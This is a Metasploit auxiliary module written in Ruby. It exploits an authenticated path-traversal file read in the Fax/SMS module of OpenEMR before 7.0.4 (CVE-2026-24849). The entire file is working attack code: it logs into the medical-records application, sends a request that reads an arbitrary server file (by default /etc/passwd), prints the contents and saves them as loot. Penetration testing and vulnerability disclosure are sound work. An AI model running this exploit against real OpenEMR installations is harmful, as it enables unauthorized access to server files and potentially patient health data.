##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 7.0.4 Authenticated Arbitrary File Read',
        'Description' => %q{
          Authenticated arbitrary file read (path traversal, CWE-22) in the Fax/SMS
          (EtherFax) module of OpenEMR prior to 7.0.4. The EtherFaxActions::disposeDoc()
          method takes the caller-supplied 'file_path' request parameter, checks
          file_exists(), and passes it straight to readfile() with no path
          canonicalization, allow-listing, or authorization check beyond holding a
          valid session. Any authenticated user can read arbitrary server-side files
          as the web-server user.
        },
        'Author' => [
          'Rezwanul Haque', # Original PoC author
          'AMENDER'         # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-24849']
        ],
        'DisclosureDate' => 'Jan 15, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'The OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [true, 'The OpenEMR password', '']),
        OptString.new('SITE', [true, 'The OpenEMR site name', 'default']),
        OptString.new('TARGETFILE', [true, 'The file to read from the server', '/etc/passwd'])
      ]
    )
  end

  def run
    cookies = do_login
    return if cookies.nil?

    do_file_read(cookies)
  end

  def do_login
    # Phase 1: Seed the PHP session by hitting the login page
    print_status('Seeding PHP session...')
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login.php'),
      'vars_get' => {
        'site' => datastore['SITE']
      }
    )

    unless res
      print_error('Connection failed while seeding session')
      return nil
    end

    cookies = res.get_cookies
    if cookies.to_s.empty?
      print_error('No session cookie received from login page')
      return nil
    end

    vprint_status("Session cookie obtained: #{cookies}")

    # Phase 2: POST login credentials
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('Connection failed during login')
      return nil
    end

    # Check for login failure indicators
    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location.include?('login_screen.php') || location.include?('error=1') ||
       body.include?('login_screen.php') || body.include?('error=1')
      print_error('Login failed - check credentials')
      return nil
    end

    # Update cookies if new ones provided
    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    # Phase 3: Follow the token_main redirect to finalize session (required on 7.0.3+)
    unless location.include?('token_main')
      print_error('Login failed - no token_main redirect received (check credentials/site)')
      return nil
    end

    print_status('Following token_main redirect to finalize session...')

    # Handle relative vs absolute redirect location
    if location.start_with?('/')
      redirect_uri = location
    elsif location.start_with?('http')
      # Extract path from full URL
      uri = URI.parse(location)
      redirect_uri = uri.request_uri
    else
      redirect_uri = normalize_uri(target_uri.path, location)
    end

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => redirect_uri,
      'cookie' => cookies
    )

    unless res
      print_error('Connection failed while finalizing session')
      return nil
    end

    new_cookies = res.get_cookies
    cookies = new_cookies unless new_cookies.to_s.empty?

    print_good('Authentication successful')
    cookies
  end

  def do_file_read(cookies)
    # Exploit the arbitrary file read vulnerability
    print_status("Attempting to read file: #{datastore['TARGETFILE']}")

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'modules', 'custom_modules', 'oe-module-faxsms', 'index.php'),
      'cookie' => cookies,
      'vars_get' => {
        'site' => datastore['SITE'],
        'type' => 'fax',
        '_ACTION_COMMAND' => 'disposeDocument',
        'file_path' => datastore['TARGETFILE'],
        'action' => 'download'
      }
    )

    unless res
      print_error('Connection failed during file read')
      return
    end

    body = res.body.to_s

    # Check for session/auth failures
    if body.include?('Site ID is missing')
      print_error('Session not valid - Site ID is missing from session data')
      return
    end

    if body.include?('session timeout') || body.include?('login_screen.php')
      print_error('Session not valid on the module endpoint - authentication may have failed')
      return
    end

    if body.include?('Problem with download')
      print_error('File read failed - file may not exist or not be readable')
      return
    end

    # Confirm vulnerability by checking for expected content
    if datastore['TARGETFILE'] == '/etc/passwd' && !body.include?('root:x:0:0')
      print_error("File read did not return expected content. Response: #{body[0, 200]}")
      return
    end

    if body.empty?
      print_error('Empty response received - file may not exist or not be readable')
      return
    end

    print_good("CVE-2026-24849 confirmed - arbitrary file read of #{datastore['TARGETFILE']}:")
    print_line(body)

    # Store the loot
    loot_path = store_loot(
      'openemr.file',
      'text/plain',
      rhost,
      body,
      datastore['TARGETFILE'],
      'OpenEMR Arbitrary File Read'
    )
    print_good("File saved to: #{loot_path}")

    # Report the vulnerability
    report_vuln(
      host: rhost,
      port: rport,
      name: name,
      refs: references,
      info: "Successfully read #{datastore['TARGETFILE']}"
    )
  end
end